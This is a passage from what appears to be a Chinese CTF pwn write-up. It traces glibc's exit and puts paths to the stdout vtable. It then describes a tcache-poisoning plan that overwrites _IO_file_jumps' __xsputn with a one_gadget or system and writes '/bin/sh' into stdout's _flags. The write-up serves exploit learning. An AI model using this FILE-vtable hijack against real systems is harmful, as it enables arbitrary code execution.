     program header to locate an eventually present PT_TLS entry.  */
#  ifndef LIBC_START_MAIN_AUXVEC_ARG
  ElfW(auxv_t) *auxvec;
  {
    char **evp = ev;
    while (*evp++ != NULL)
      ;
    auxvec = (ElfW(auxv_t) *) evp;
  }
#  endif
  _dl_aux_init (auxvec);
  if (GL(dl_phdr) == NULL)
# endif
    {
      /* Starting from binutils-2.23, the linker will define the
         magic symbol __ehdr_start to point to our own ELF header
         if it is visible in a segment that also includes the phdrs.
         So we can set up _dl_phdr and _dl_phnum even without any
         information from auxv.  */

      extern const ElfW(Ehdr) __ehdr_start
# if BUILD_PIE_DEFAULT
	__attribute__ ((visibility ("hidden")));
# else
	__attribute__ ((weak, visibility ("hidden")));
      if (&__ehdr_start != NULL)
# endif
        {
          assert (__ehdr_start.e_phentsize == sizeof *GL(dl_phdr));
          GL(dl_phdr) = (const void *) &__ehdr_start + __ehdr_start.e_phoff;
          GL(dl_phnum) = __ehdr_start.e_phnum;
        }
    }

  /* Initialize very early so that tunables can use it.  */
  __libc_init_secure ();

  __tunables_init (__environ);

  ARCH_INIT_CPU_FEATURES ();

  /* Do static pie self relocation after tunables and cpu features
     are setup for ifunc resolvers. Before this point relocations
     must be avoided.  */
  _dl_relocate_static_pie ();

  /* Perform IREL{,A} relocations.  */
  ARCH_SETUP_IREL ();

  /* The stack guard goes into the TCB, so initialize it early.  */
  ARCH_SETUP_TLS ();

  /* In some architectures, IREL{,A} relocations happen after TLS setup in
     order to let IFUNC resolvers benefit from TCB information, e.g. powerpc's
     hwcap and platform fields available in the TCB.  */
  ARCH_APPLY_IREL ();

  /* Set up the stack checker's canary.  */
  uintptr_t stack_chk_guard = _dl_setup_stack_chk_guard (_dl_random);
# ifdef THREAD_SET_STACK_GUARD
  THREAD_SET_STACK_GUARD (stack_chk_guard);
# else
  __stack_chk_guard = stack_chk_guard;
# endif

# ifdef DL_SYSDEP_OSCHECK
  {
    /* This needs to run to initiliaze _dl_osversion before TLS
       setup might check it.  */
    DL_SYSDEP_OSCHECK (__libc_fatal);
  }
# endif

  /* Initialize libpthread if linked in.  */
  if (__pthread_initialize_minimal != NULL)
    __pthread_initialize_minimal ();

  /* Set up the pointer guard value.  */
  uintptr_t pointer_chk_guard = _dl_setup_pointer_guard (_dl_random,
							 stack_chk_guard);
# ifdef THREAD_SET_POINTER_GUARD
  THREAD_SET_POINTER_GUARD (pointer_chk_guard);
# else
  __pointer_chk_guard_local = pointer_chk_guard;
# endif

#endif /* !SHARED  */

  /* Register the destructor of the dynamic linker if there is any.  */
  if (__glibc_likely (rtld_fini != NULL))
    __cxa_atexit ((void (*) (void *)) rtld_fini, NULL, NULL);

#ifndef SHARED
  /* Perform early initialization.  In the shared case, this function
     is called from the dynamic loader as early as possible.  */
  __libc_early_init (true);

  /* Call the initializer of the libc.  This is only needed here if we
     are compiling for the static library in which case we haven't
     run the constructors in `_dl_start_user'.  */
  __libc_init_first (argc, argv, __environ);

  /* Register the destructor of the statically-linked program.  */
  __cxa_atexit (call_fini, NULL, NULL);

  /* Some security at this point.  Prevent starting a SUID binary where
     the standard file descriptors are not opened.  We have to do this
     only for statically linked applications since otherwise the dynamic
     loader did the work already.  */
  if (__builtin_expect (__libc_enable_secure, 0))
    __libc_check_standard_fds ();
#endif /* !SHARED */

  /* Call the initializer of the program, if any.  */
#ifdef SHARED
  if (__builtin_expect (GLRO(dl_debug_mask) & DL_DEBUG_IMPCALLS, 0))
    GLRO(dl_debug_printf) ("\ninitialize program: %s\n\n", argv[0]);

  if (init != NULL)
    /* This is a legacy program which supplied its own init
       routine.  */
    (*init) (argc, argv, __environ MAIN_AUXVEC_PARAM);
  else
    /* This is a current program.  Use the dynamic segment to find
       constructors.  */
    call_init (argc, argv, __environ);
#else /* !SHARED */
  call_init (argc, argv, __environ);
#endif /* SHARED */

#ifdef SHARED
  /* Auditing checkpoint: we have a new object.  */
  if (__glibc_unlikely (GLRO(dl_naudit) > 0))
    {
      struct audit_ifaces *afct = GLRO(dl_audit);
      struct link_map *head = GL(dl_ns)[LM_ID_BASE]._ns_loaded;
      for (unsigned int cnt = 0; cnt < GLRO(dl_naudit); ++cnt)
	{
	  if (afct->preinit != NULL)
	    afct->preinit (&link_map_audit_state (head, cnt)->cookie);

	  afct = afct->next;
	}
    }
#endif

#ifdef SHARED
  if (__glibc_unlikely (GLRO(dl_debug_mask) & DL_DEBUG_IMPCALLS))
    GLRO(dl_debug_printf) ("\ntransferring control: %s\n\n", argv[0]);
#endif

#ifndef SHARED
  _dl_debug_initialize (0, LM_ID_BASE);
#endif

  __libc_start_call_main (main, argc, argv MAIN_AUXVEC_PARAM);		// <=
}
```

很长，但是看最后一行就好了，调用的是`__libc_start_call_main`，在`sysdeps/nptl/libc_start_call_main.h`中

PS：源码我就不省略了，在博客上留个备份方便看，反正有代码折叠

```c
_Noreturn static void
__libc_start_call_main (int (*main) (int, char **, char ** MAIN_AUXVEC_DECL),
                        int argc, char **argv
#ifdef LIBC_START_MAIN_AUXVEC_ARG
                            , ElfW(auxv_t) *auxvec
#endif
                        )
{
  int result;

  /* Memory for the cancellation buffer.  */
  struct pthread_unwind_buf unwind_buf;

  int not_first_call;
  DIAG_PUSH_NEEDS_COMMENT;
#if __GNUC_PREREQ (7, 0)
  /* This call results in a -Wstringop-overflow warning because struct
     pthread_unwind_buf is smaller than jmp_buf.  setjmp and longjmp
     do not use anything beyond the common prefix (they never access
     the saved signal mask), so that is a false positive.  */
  DIAG_IGNORE_NEEDS_COMMENT (11, "-Wstringop-overflow=");
#endif
  not_first_call = setjmp ((struct __jmp_buf_tag *) unwind_buf.cancel_jmp_buf);
  DIAG_POP_NEEDS_COMMENT;
  if (__glibc_likely (! not_first_call))
    {
      struct pthread *self = THREAD_SELF;

      /* Store old info.  */
      unwind_buf.priv.data.prev = THREAD_GETMEM (self, cleanup_jmp_buf);
      unwind_buf.priv.data.cleanup = THREAD_GETMEM (self, cleanup);

      /* Store the new cleanup handler info.  */
      THREAD_SETMEM (self, cleanup_jmp_buf, &unwind_buf);

      /* Run the program.  */
      result = main (argc, argv, __environ MAIN_AUXVEC_PARAM);
    }
  else
    {
      /* Remove the thread-local data.  */
      __nptl_deallocate_tsd ();

      /* One less thread.  Decrement the counter.  If it is zero we
         terminate the entire process.  */
      result = 0;
      if (! atomic_decrement_and_test (&__nptl_nthreads))
        /* Not much left to do but to exit the thread, not the process.  */
	while (1)
	  INTERNAL_SYSCALL_CALL (exit, 0);
    }

  exit (result);		// <=
}
```

也很长，但也是直接看最后一行，就是拿`main`函数的返回值传给`exit`函数进行退出

或者也可以直接自己编个程序上`gdb`看，会更直观

![](./images/03.webp)

#### exit函数

有了这个结论再来看`exit`函数，在`stdlib/exit.c`

```c
void
exit (int status)
{
  __run_exit_handlers (status, &__exit_funcs, true, true);
}
libc_hidden_def (exit)
```

也就是调用`__run_exit_handlers`，而且`run_list_atexit`和`run_dtors`都是`true`

```c
/* Call all functions registered with `atexit' and `on_exit',
   in the reverse of the order in which they were registered
   perform stdio cleanup, and terminate program execution with STATUS.  */
void
attribute_hidden
__run_exit_handlers (int status, struct exit_function_list **listp,
		     bool run_list_atexit, bool run_dtors)
{
  /* First, call the TLS destructors.  */
#ifndef SHARED
  if (&__call_tls_dtors != NULL)
#endif
    if (run_dtors)
      __call_tls_dtors ();

  __libc_lock_lock (__exit_funcs_lock);

  /* We do it this way to handle recursive calls to exit () made by
     the functions registered with `atexit' and `on_exit'. We call
     everyone on the list and use the status value in the last
     exit (). */
  while (true)
    {
      struct exit_function_list *cur = *listp;

      if (cur == NULL)
	{
	  /* Exit processing complete.  We will not allow any more
	     atexit/on_exit registrations.  */
	  __exit_funcs_done = true;
	  break;
	}

      while (cur->idx > 0)
	{
	  struct exit_function *const f = &cur->fns[--cur->idx];
	  const uint64_t new_exitfn_called = __new_exitfn_called;

	  switch (f->flavor)
	    {
	      void (*atfct) (void);
	      void (*onfct) (int status, void *arg);
	      void (*cxafct) (void *arg, int status);
	      void *arg;

	    case ef_free:
	    case ef_us:
	      break;
	    case ef_on:
	      onfct = f->func.on.fn;
	      arg = f->func.on.arg;
#ifdef PTR_DEMANGLE
	      PTR_DEMANGLE (onfct);
#endif
	      /* Unlock the list while we call a foreign function.  */
	      __libc_lock_unlock (__exit_funcs_lock);
	      onfct (status, arg);
	      __libc_lock_lock (__exit_funcs_lock);
	      break;
	    case ef_at:
	      atfct = f->func.at;
#ifdef PTR_DEMANGLE
	      PTR_DEMANGLE (atfct);
#endif
	      /* Unlock the list while we call a foreign function.  */
	      __libc_lock_unlock (__exit_funcs_lock);
	      atfct ();
	      __libc_lock_lock (__exit_funcs_lock);
	      break;
	    case ef_cxa:
	      /* To avoid dlclose/exit race calling cxafct twice (BZ 22180),
		 we must mark this function as ef_free.  */
	      f->flavor = ef_free;
	      cxafct = f->func.cxa.fn;
	      arg = f->func.cxa.arg;
#ifdef PTR_DEMANGLE
	      PTR_DEMANGLE (cxafct);
#endif
	      /* Unlock the list while we call a foreign function.  */
	      __libc_lock_unlock (__exit_funcs_lock);
	      cxafct (arg, status);
	      __libc_lock_lock (__exit_funcs_lock);
	      break;
	    }

	  if (__glibc_unlikely (new_exitfn_called != __new_exitfn_called))
	    /* The last exit function, or another thread, has registered
	       more exit functions.  Start the loop over.  */
            continue;
	}

      *listp = cur->next;
      if (*listp != NULL)
	/* Don't free the last element in the chain, this is the statically
	   allocate element.  */
	free (cur);
    }

  __libc_lock_unlock (__exit_funcs_lock);

  if (run_list_atexit)
    RUN_HOOK (__libc_atexit, ());		// <=

  _exit (status);
}
```

也是很长，直接看最后几行就好了，有一个

```c
if (run_list_atexit)
  RUN_HOOK (__libc_atexit, ());
```

而调用`exit`进行退出时，默认`run_list_atexit = true`，所以就会调用到这个`hook`

PS：有空再研究这个`hook`能不能劫持的，又留一个坑

看一下`libio/genops.c`，有一句

```c
text_set_element(__libc_atexit, _IO_cleanup);
```

也就是`__run_exit_handlers`的最后会执行`_IO_cleanup`，这个函数也在`libio/genops.c`中

```c
int
_IO_cleanup (void)
{
  /* We do *not* want locking.  Some threads might use streams but
     that is their problem, we flush them underneath them.  */
  int result = _IO_flush_all_lockp (0);

  /* We currently don't have a reliable mechanism for making sure that
     C++ static destructors are executed in the correct order.
     So it is possible that other static destructors might want to
     write to cout - and they're supposed to be able to do so.

     The following will make the standard streambufs be unbuffered,
     which forces any output from late destructors to be written out. */
  _IO_unbuffer_all ();

  return result;
}
```

可以看到调用了`_IO_flush_all_lockp`和`_IO_unbuffer_all`

其中再`_IO_flush_all_lockp`中调用了`_IO_OVERFLOW`

```c
int
_IO_flush_all_lockp (int do_lock)
{
  int result = 0;
  FILE *fp;

#ifdef _IO_MTSAFE_IO
  _IO_cleanup_region_start_noarg (flush_cleanup);
  _IO_lock_lock (list_all_lock);
#endif

  for (fp = (FILE *) _IO_list_all; fp != NULL; fp = fp->_chain)
    {
      run_fp = fp;
      if (do_lock)
	_IO_flockfile (fp);

      if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)
	   || (_IO_vtable_offset (fp) == 0
	       && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr
				    > fp->_wide_data->_IO_write_base))
	   )
	  && _IO_OVERFLOW (fp, EOF) == EOF)		// <=
	result = EOF;
... ...
}
```

而在`_IO_unbuffer_all`中调用了`_IO_SETBUF`

```c
static void
_IO_unbuffer_all (void)
{
  FILE *fp;

#ifdef _IO_MTSAFE_IO
  _IO_cleanup_region_start_noarg (flush_cleanup);
  _IO_lock_lock (list_all_lock);
#endif

  for (fp = (FILE *) _IO_list_all; fp; fp = fp->_chain)
    {
      int legacy = 0;

#if SHLIB_COMPAT (libc, GLIBC_2_0, GLIBC_2_1)
      if (__glibc_unlikely (_IO_vtable_offset (fp) != 0))
	legacy = 1;
#endif

      if (! (fp->_flags & _IO_UNBUFFERED)
	  /* Iff stream is un-orientated, it wasn't used. */
	  && (legacy || fp->_mode != 0))
	{
#ifdef _IO_MTSAFE_IO
	  int cnt;
#define MAXTRIES 2
	  for (cnt = 0; cnt < MAXTRIES; ++cnt)
	    if (fp->_lock == NULL || _IO_lock_trylock (*fp->_lock) == 0)
	      break;
	    else
	      /* Give the other thread time to finish up its use of the
		 stream.  */
	      __sched_yield ();
#endif

	  if (! legacy && ! dealloc_buffers && !(fp->_flags & _IO_USER_BUF))
	    {
	      fp->_flags |= _IO_USER_BUF;

	      fp->_freeres_list = freeres_list;
	      freeres_list = fp;
	      fp->_freeres_buf = fp->_IO_buf_base;
	    }

	  _IO_SETBUF (fp, NULL, 0);		// <=
... ...
}
```

到这里如果要继续打的话应该就是改`fp`的`vtable`，然后绕过这两个函数之一的上面那一堆`if`判断条件，接着让程序退出，最后执行被改掉的`vtable`中的函数

因为像前面说的，这个程序并不会退出，所以这里就不再继续追下去了

### puts的攻击链

接下来看一条这个题目可以用的攻击链

首先可以看到题目用`puts`函数进行输出，这个函数肯定是一个`IO`相关的函数，所以追一下

在`libio/ioputs.c`中

```c
int
_IO_puts (const char *str)
{
  int result = EOF;
  size_t len = strlen (str);
  _IO_acquire_lock (stdout);

  if ((_IO_vtable_offset (stdout) != 0
       || _IO_fwide (stdout, -1) == -1)
      && _IO_sputn (stdout, str, len) == len		// <=
      && _IO_putc_unlocked ('\n', stdout) != EOF)
    result = MIN (INT_MAX, len + 1);

  _IO_release_lock (stdout);
  return result;
}

weak_alias (_IO_puts, puts)
libc_hidden_def (_IO_puts)
```

可以看到`puts`是`_IO_puts`的别名，而`_IO_puts`内部调用的是`_IO_sputn (stdout, str, len)`

在`libioP.h`中

```c
#define _IO_XSPUTN(FP, DATA, N) JUMP2 (__xsputn, FP, DATA, N)
#define _IO_sputn(__fp, __s, __n) _IO_XSPUTN (__fp, __s, __n)
```

阿哲，怎么变成`vtable`了

所以到这里大概的意思是，`_IO_sputn`其实是调用了`stdout`的`vtable`中的`__xsputn`函数

#### 追stdout

那么接下来就要看看`stdout`的`vtable`是什么，先找到`libio/stdfiles.c`

```c
#ifdef _IO_MTSAFE_IO
# define DEF_STDFILE(NAME, FD, CHAIN, FLAGS) \
  static _IO_lock_t _IO_stdfile_##FD##_lock = _IO_lock_initializer; \
  static struct _IO_wide_data _IO_wide_data_##FD \
    = { ._wide_vtable = &_IO_wfile_jumps }; \
  struct _IO_FILE_plus NAME \
    = {FILEBUF_LITERAL(CHAIN, FLAGS, FD, &_IO_wide_data_##FD), \
       &_IO_file_jumps};
#else
# define DEF_STDFILE(NAME, FD, CHAIN, FLAGS) \
  static struct _IO_wide_data _IO_wide_data_##FD \
    = { ._wide_vtable = &_IO_wfile_jumps }; \
  struct _IO_FILE_plus NAME \
    = {FILEBUF_LITERAL(CHAIN, FLAGS, FD, &_IO_wide_data_##FD), \
       &_IO_file_jumps};		// <=
#endif

DEF_STDFILE(_IO_2_1_stdin_, 0, 0, _IO_NO_WRITES);
DEF_STDFILE(_IO_2_1_stdout_, 1, &_IO_2_1_stdin_, _IO_NO_READS);
DEF_STDFILE(_IO_2_1_stderr_, 2, &_IO_2_1_stdout_, _IO_NO_READS+_IO_UNBUFFERED);

struct _IO_FILE_plus *_IO_list_all = &_IO_2_1_stderr_;
libc_hidden_data_def (_IO_list_all)
```

如果不考虑宽字符的话只用关心

```c
struct _IO_FILE_plus NAME \
  = {FILEBUF_LITERAL(CHAIN, FLAGS, FD, &_IO_wide_data_##FD), \
     &_IO_file_jumps};
```

还记得`_IO_FILE_plus`定义的话，第一个是`file`，第二个就是`vtable`，那么`stdin`、`stdout`和`stderr`的`vtable`都是`_IO_file_jumps`

另外在`vtables.c`的`check`中

```c
/* Some variants of libstdc++ interpose _IO_2_1_stdin_ etc. and
   install their own vtables directly, without calling _IO_init or
   other functions.  Detect this by looking at the vtables values
   during startup, and disable vtable validation in this case.  */
#ifdef SHARED
__attribute__ ((constructor))
static void
check_stdfiles_vtables (void)
{
  if (_IO_2_1_stdin_.vtable != &_IO_file_jumps
      || _IO_2_1_stdout_.vtable != &_IO_file_jumps
      || _IO_2_1_stderr_.vtable != &_IO_file_jumps)
    IO_set_accept_foreign_vtables (&_IO_vtable_check);
}
#endif
```

也表明了这三个东西的`vtable`是`_IO_file_jumps`

追到`libio/fileops.c`

```c
#define JUMP_INIT(NAME, VALUE) VALUE
#define JUMP_INIT_DUMMY JUMP_INIT(dummy, 0), JUMP_INIT (dummy2, 0)

const struct _IO_jump_t _IO_file_jumps libio_vtable =
{
  JUMP_INIT_DUMMY,
  JUMP_INIT(finish, _IO_file_finish),
  JUMP_INIT(overflow, _IO_file_overflow),
  JUMP_INIT(underflow, _IO_file_underflow),
  JUMP_INIT(uflow, _IO_default_uflow),
  JUMP_INIT(pbackfail, _IO_default_pbackfail),
  JUMP_INIT(xsputn, _IO_file_xsputn),				// <=
  JUMP_INIT(xsgetn, _IO_file_xsgetn),
  JUMP_INIT(seekoff, _IO_new_file_seekoff),
  JUMP_INIT(seekpos, _IO_default_seekpos),
  JUMP_INIT(setbuf, _IO_new_file_setbuf),
  JUMP_INIT(sync, _IO_new_file_sync),
  JUMP_INIT(doallocate, _IO_file_doallocate),
  JUMP_INIT(read, _IO_file_read),
  JUMP_INIT(write, _IO_new_file_write),
  JUMP_INIT(seek, _IO_file_seek),
  JUMP_INIT(close, _IO_file_close),
  JUMP_INIT(stat, _IO_file_stat),
  JUMP_INIT(showmanyc, _IO_default_showmanyc),
  JUMP_INIT(imbue, _IO_default_imbue)
};
libc_hidden_data_def (_IO_file_jumps)
```

也就是我想要的`_IO_sputn`函数就是`_IO_file_xsputn`函数，在同一个文件`libio/fileops.c`中

```c
size_t
_IO_new_file_xsputn (FILE *f, const void *data, size_t n)
{
  const char *s = (const char *) data;
  size_t to_do = n;
  int must_flush = 0;
  size_t count = 0;

  if (n <= 0)
    return 0;
  /* This is an optimized implementation.
     If the amount to be written straddles a block boundary
     (or the filebuf is unbuffered), use sys_write directly. */

  /* First figure out how much space is available in the buffer. */
  if ((f->_flags & _IO_LINE_BUF) && (f->_flags & _IO_CURRENTLY_PUTTING))
    {
          count = f->_IO_buf_end - f->_IO_write_ptr;
      if (count >= n)
	{
	  const char *p;
	  for (p = s + n; p > s; )
	    {
	      if (*--p == '\n')
		{
		  count = p - s + 1;
		  must_flush = 1;
		  break;
		}
	    }
	}
    }
  else if (f->_IO_write_end > f->_IO_write_ptr)
    count = f->_IO_write_end - f->_IO_write_ptr; /* Space available. */

  /* Then fill the buffer. */
  if (count > 0)
    {
      if (count > to_do)
	count = to_do;
      f->_IO_write_ptr = __mempcpy (f->_IO_write_ptr, s, count);
      s += count;
      to_do -= count;
    }
  if (to_do + must_flush > 0)				// <=
    {
      size_t block_size, do_write;
      /* Next flush the (full) buffer. */
      if (_IO_OVERFLOW (f, EOF) == EOF)
	/* If nothing else has to be written we must not signal the
	   caller that everything has been written.  */
	return to_do == 0 ? EOF : n - to_do;
... ...
}
libc_hidden_ver (_IO_new_file_xsputn, _IO_file_xsputn)
```

可以看到如果`to_do + must_flush > 0`的话就会执行`_IO_OVERFLOW(stdout, EOF)`

#### 绕过条件

那么问题就剩下怎么绕过`to_do + must_flush > 0`进入`_IO_OVERFLOW`函数了

往上看一下，有两种方法

1. 可以让`must_flush = 1`，也就`flags`需要满足`(f->_flags & _IO_LINE_BUF) && (f->_flags & _IO_CURRENTLY_PUTTING)`，然后`buffer`足够大`f->_IO_buf_end - f->_IO_write_ptr`，最后还要`puts`的字符串中有换行`\n`
2. 也可以`to_do > 0`，就是需要`count = f->_IO_write_end - f->_IO_write_ptr < to_do`，这好像也就是发生了溢出的意思

##### 方法.1（NG）

先来看第一种，还记得这个东西的话

```c
FILEBUF_LITERAL(CHAIN, FLAGS, FD, &_IO_wide_data_##FD)
```

`FILEBUF_LITERAL`的定义在`libio/libioP.h`中

```c
#ifdef _IO_MTSAFE_IO
/* check following! */
# ifdef _IO_USE_OLD_IO_FILE
#  define FILEBUF_LITERAL(CHAIN, FLAGS, FD, WDP) \
       { _IO_MAGIC+_IO_LINKED+_IO_IS_FILEBUF+FLAGS, \
	 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, (FILE *) CHAIN, FD, \
	 0, _IO_pos_BAD, 0, 0, { 0 }, &_IO_stdfile_##FD##_lock }
# else
#  define FILEBUF_LITERAL(CHAIN, FLAGS, FD, WDP) \
       { _IO_MAGIC+_IO_LINKED+_IO_IS_FILEBUF+FLAGS, \
	 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, (FILE *) CHAIN, FD, \
	 0, _IO_pos_BAD, 0, 0, { 0 }, &_IO_stdfile_##FD##_lock, _IO_pos_BAD,\
	 NULL, WDP, 0 }
# endif
#else
# ifdef _IO_USE_OLD_IO_FILE
#  define FILEBUF_LITERAL(CHAIN, FLAGS, FD, WDP) \
       { _IO_MAGIC+_IO_LINKED+_IO_IS_FILEBUF+FLAGS, \
	 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, (FILE *) CHAIN, FD, \
	 0, _IO_pos_BAD }
# else
#  define FILEBUF_LITERAL(CHAIN, FLAGS, FD, WDP) \
       { _IO_MAGIC+_IO_LINKED+_IO_IS_FILEBUF+FLAGS, \			// <=
	 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, (FILE *) CHAIN, FD, \
	 0, _IO_pos_BAD, 0, 0, { 0 }, 0, _IO_pos_BAD, \
	 NULL, WDP, 0 }
# endif
#endif
```

也就是`stdio->_flags`会设置成

```c
_IO_MAGIC+_IO_LINKED+_IO_IS_FILEBUF+FLAGS
```

看一下`libio/libio.h`中

```c
#define _IO_MAGIC         0xFBAD0000 /* Magic number */
#define _IO_LINKED            0x0080 /* In the list of all open files.  */
#define _IO_IS_FILEBUF        0x2000
#define _IO_NO_READS          0x0004 /* Reading not allowed.  */// FLAGS == _IO_NO_READS

#define _IO_LINE_BUF          0x0200
#define _IO_CURRENTLY_PUTTING 0x0800
```

emmm，好像没戏

##### 方法.2

第二种的话首先要知道`f->_IO_write_end`和`f->_IO_write_ptr`是多少，问题是这个值是在哪里初始化的

翻到`main`函数开始的地方，可以发现有三个`setvbuf`，据介绍的话这个函数会设置缓冲区大小

![](./images/04.webp)

PS：上面的`isnan`本来是`alarm`，我调试的时候改了

追一下，`setvbuf`的定义在`libio/iosetvbuf.c`

```c
#define _IOFBF 0 /* Fully buffered. */
#define _IOLBF 1 /* Line buffered. */
#define _IONBF 2 /* No buffering. */

int
_IO_setvbuf (FILE *fp, char *buf, int mode, size_t size)
{
  int result;
  CHECK_FILE (fp, EOF);
  _IO_acquire_lock (fp);
  switch (mode)
    {
... ...
    case _IONBF:											// <=
      fp->_flags &= ~_IO_LINE_BUF;
      fp->_flags |= _IO_UNBUFFERED;
      buf = NULL;
      size = 0;
      break;
... ...
    }
  result = _IO_SETBUF (fp, buf, size) == NULL ? EOF : 0;	// <=

unlock_return:
  _IO_release_lock (fp);
  return result;
}
libc_hidden_def (_IO_setvbuf)

weak_alias (_IO_setvbuf, setvbuf)
```

按题目的输入的话，会调用`_IO_SETBUF(stdout, NULL, 0)`，查`stdout`的`vtable`可以知道`_IO_SETBUF`是`libio/fileops.c`的`_IO_new_file_setbuf`

```c
FILE *
_IO_new_file_setbuf (FILE *fp, char *p, ssize_t len)
{
  if (_IO_default_setbuf (fp, p, len) == NULL)	// <=
    return NULL;

  fp->_IO_write_base = fp->_IO_write_ptr = fp->_IO_write_end
    = fp->_IO_buf_base;
  _IO_setg (fp, fp->_IO_buf_base, fp->_IO_buf_base, fp->_IO_buf_base);

  return fp;
}
libc_hidden_ver (_IO_new_file_setbuf, _IO_file_setbuf)
```

这里其实就是包了一层，所以实际调用的是`_IO_default_setbuf(stdout, NULL, 0)`，这东西在`libio/genops.c`

```c
void
_IO_setb (FILE *f, char *b, char *eb, int a)
{
  if (f->_IO_buf_base && !(f->_flags & _IO_USER_BUF))
    free (f->_IO_buf_base);
  f->_IO_buf_base = b;
  f->_IO_buf_end = eb;
  if (a)
    f->_flags &= ~_IO_USER_BUF;
  else
    f->_flags |= _IO_USER_BUF;
}
libc_hidden_def (_IO_setb)

FILE *
_IO_default_setbuf (FILE *fp, char *p, ssize_t len)
{
    if (_IO_SYNC (fp) == EOF)
	return NULL;
    if (p == NULL || len == 0)	// <=
      {
	fp->_flags |= _IO_UNBUFFERED;
	_IO_setb (fp, fp->_shortbuf, fp->_shortbuf+1, 0);
      }
    else
      {
	fp->_flags &= ~_IO_UNBUFFERED;
	_IO_setb (fp, p, p+len, 0);
      }
    fp->_IO_write_base = fp->_IO_write_ptr = fp->_IO_write_end = 0;
    fp->_IO_read_base = fp->_IO_read_ptr = fp->_IO_read_end = 0;
    return fp;
}
```

整合起来，就是`stdout->_IO_buf_base`和`stdout->_IO_buf_end`分别指向`struct _IO_FILE`结构的`char _shortbuf[1]`的头和尾，也就是这个缓冲区只有一字节的大小

也就是`count = f->_IO_write_end - f->_IO_write_ptr`的值最大也是`1`，而`to_do`的值是`puts`的字符串的长度，所以只要`puts`一个长度大于`1`的字符串就可以触发`_IO_OVERFLOW(stdout, EOF)`了

### _IO_file_jumps居然可写？？？

虽然这里已经可以触发`_IO_OVERFLOW`，按照上面分析的话，接下来需要找到`_IO_OVERFLOW`的漏洞，或者找到其他`struct _IO_FILE`结构的函数的漏洞，然后把`_IO_OVERFLOW`指向这个函数（注意因为有检查）

但是看了一下，NSS上这题才两百多分，不太可能有这么复杂的操作吧，所以看了一眼Wp，发现`_IO_file_jumps`居然是可写的，woc？

因为正常情况下，定义是`const struct _IO_jump_t _IO_file_jumps libio_vtable`，是个`const`变量，所以应该是不可修改的，我自己本地的调试库可是不可写的

所以这应该就是出题人做了简化了…

如果`_IO_file_jumps`可写的话那么就很简单了，接下来只需要把`_IO_file_jumps`的`__xsputn`的`_IO_file_xsputn`改成`one_gadget`就好了

注意这里写的时候要把堆块分配到`_IO_file_jumps`，而不能`_IO_file_jumps+0x10`，因为分配到`_IO_file_jumps+0x10`的话，`tcache_get`的`e->key = 0`会把`_IO_file_xsputn`覆盖成`0`，在下一次`puts`的时候就会使得程序崩溃

而分配到`_IO_file_jumps`的话只会把`dummy`覆盖成`0`

# Part.4 【外传】调system

虽然这题可以调`one_gadget`，但并不是所有题都会有可用的`one_gadget`（也虽然正常不会给`_IO_file_jumps`写权限就是了

那么没有可用的`one_gadget`时怎么办呢，就要回到传统的`system("/bin/sh")`了

这就涉及到如何给`vtable`的函数传参了，或者像[笔记vol.1](https://tover.xyz/p/PWN-Note-1-Tcache-and-Setcontext/)那样，限制不能执行`execve`的话，也要调`setcontext`转移到栈中

PS：一些更高级的方法如[House of Some 2](https://blog.csome.cc/p/house-of-some-2/)也可以把控制流劫持到栈上，不过这就有点复杂了，留到下一篇再慢慢学（逃

首先，现在的情况已经可以往`_IO_file_jumps`的`__xsputn`位置写入`system`，那么剩下的问题其实是如何给`system`传参数

根据上面的分析，在调用`_IO_new_file_xsputn`时，会触发`_IO_OVERFLOW(stdout, EOF)`

如果把`__xsputn`改成`system`的话，那么就是调用了`system(stdout)`

注意，因为`system`函数只有一个入参，所以`EOF`不用管

```c
/* Execute the given line as a shell command.

   This function is a cancellation point and therefore not marked with
   __THROW.  */
extern int system (const char *__command) __wur;
```

再看`stdout`长什么样，`stdout`的类型是`_IO_FILE_plus`，回顾一下，定义是

```c
struct _IO_FILE_plus
{
  FILE file;
  const struct _IO_jump_t *vtable;
};
```

所以也相当于调用了`system(stdout.file)`，注意`stdout.file`是可写的，而且不会有校验，所以可以往`stdout.file`写上`/bin/sh\x00`

理论是这样，但是实际上，这样写的话会覆盖`stdout.file._flags`，至于覆盖了这东西后程序还能不能正常运行，就要看运气了

```c
struct _IO_FILE
{
  int _flags;		/* High-order word is _IO_MAGIC; rest is flags. */

  /* The following pointers correspond to the C++ streambuf protocol. */
  char *_IO_read_ptr;	/* Current read pointer */
  char *_IO_read_end;	/* End of get area. */
  char *_IO_read_base;	/* Start of putback+get area. */
... ...
};
```

至少在我调的时候，发现把`stdout.file._flags`覆盖成`/bin/sh\x00`后，程序会一直卡在`0x1285`的`call read`中

那么改如何避免`_flags`被修改后的错误呢，我的方法是，先去把`system`写到`_IO_file_jumps`中，因为`system`在执行失败是并不会阻塞或者使程序退出，所以即使在`puts`时执行了`system(stdout.file._flags)`也不会有太大的问题

接着在把`stdout.file._flags`覆盖为`/bin/sh\x00`后，由于这个操作是在`edit`中进行，`edit`成功后，会先执行`puts("Done")`，再返回到`main`中执行`0x1285`的`call read`

也就是说，在程序被阻塞前，已经可以通过`system("/bin/sh")`拿到`shell`了

理论如此，下面补充一下细节

首先在Part.2中泄露完`libc_base`后，`tcachebin`上大概是

```
-> chunk7 -> chunk6 -> ... -> chunk0
```

这时如果把`chunk7`的`fd`改成`stdout`的地址，那么就是

```
-> chunk7 -> &stdout
```

这样在`add`两次后（令两个堆块为`chunk10`和`chunk11`），就可以把堆块`chunk11`分配到`stdout`上，注意这时会在`stdout`之前的`0x10`的位置写上堆块头，但这里是`stderr`的`vtable`地址，只要不触发`stderr`好像就问题不大

当然这时`tcachebin`也会坏掉，但没关系，只需要在`delete`调一个堆块，比如`chunk10`，`tcachebin`就会变成

```
-> chunk10 -> (corrupted)
```

然后再同样的操作，把`chunk10`的`fd`改成`_IO_file_jumps`的地址，就是

```
-> chunk10 -> &_IO_file_jumps
```

`add`两次后（令两个堆块为`chunk12`和`chunk13`），就可以把`chunk13`分配到`_IO_file_jumps`上

这时就可以用`edit`把`_IO_file_jumps`的`__xsputn`覆盖为`system`

同样的操作，通过对`chunk11`的`edit`就可以往`stdout.file._flags`写上`/bin/sh\x00`

